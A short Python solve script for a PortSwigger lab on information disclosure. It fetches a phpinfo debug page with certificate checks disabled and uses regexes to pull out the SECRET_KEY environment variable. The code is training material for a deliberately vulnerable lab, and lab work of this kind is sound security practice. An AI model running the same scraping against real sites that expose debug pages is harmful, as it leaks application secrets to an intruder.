#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Information disclosure on debug page.

Fetches the phpinfo debug page and extracts the SECRET_KEY environment variable.
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings()

DEBUG_PATH = "/cgi-bin/phpinfo.php"


def exploit(lab_host: str) -> str:
    url = f"https://{lab_host}{DEBUG_PATH}"
    resp = requests.get(url, verify=False)

    if resp.status_code != 200:
        return f"Debug page returned {resp.status_code} — path may differ."

    match = re.search(r'SECRET_KEY[^<]*<[^>]+>([^<]+)<', resp.text)
    if match:
        return match.group(1).strip()

    match = re.search(r'SECRET_KEY\s*</td><td[^>]*>([^<]+)<', resp.text)
    if match:
        return match.group(1).strip()

    return "SECRET_KEY not found — check the debug page manually."


def main():
    parser = argparse.ArgumentParser(
        description="Extract SECRET_KEY from phpinfo debug page"
    )
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    args = parser.parse_args()

    print(f"[*] Fetching {DEBUG_PATH} on {args.lab_host}")
    secret = exploit(args.lab_host)
    print(f"[+] SECRET_KEY: {secret}")
    print("[*] Submit this value to solve the lab.")


if __name__ == "__main__":
    main()
